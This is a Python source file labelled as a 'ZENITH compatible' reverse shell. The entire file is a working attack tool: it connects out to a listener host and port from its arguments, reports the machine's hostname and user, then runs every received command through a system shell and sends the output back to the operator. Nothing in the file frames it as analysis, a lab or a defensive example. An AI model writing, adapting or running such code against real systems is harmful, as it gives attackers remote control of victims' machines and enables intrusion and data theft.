#!/usr/bin/env python3
"""
Python Reverse Shell - ZENITH Compatible
"""

import socket
import subprocess
import os
import sys

def reverse_shell(ip, port):
    """Connect back to ZENITH listener"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((ip, port))
        
        # Send system info
        s.send(f"Connected from {socket.gethostname()}\n".encode())
        s.send(f"User: {os.getlogin()}\n".encode())
        
        # Interactive shell
        while True:
            data = s.recv(1024).decode()
            if not data:
                break
            if data.strip() == 'exit':
                break
                
            # Execute command
            proc = subprocess.Popen(data, shell=True, 
                                  stdout=subprocess.PIPE, 
                                  stderr=subprocess.PIPE,
                                  stdin=subprocess.PIPE)
            stdout, stderr = proc.communicate()
            
            # Send output
            if stdout:
                s.send(stdout)
            if stderr:
                s.send(stderr)
                
    except Exception as e:
        print(f"Error: {e}")
    finally:
        s.close()

if __name__ == "__main__":
    ip = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    reverse_shell(ip, port)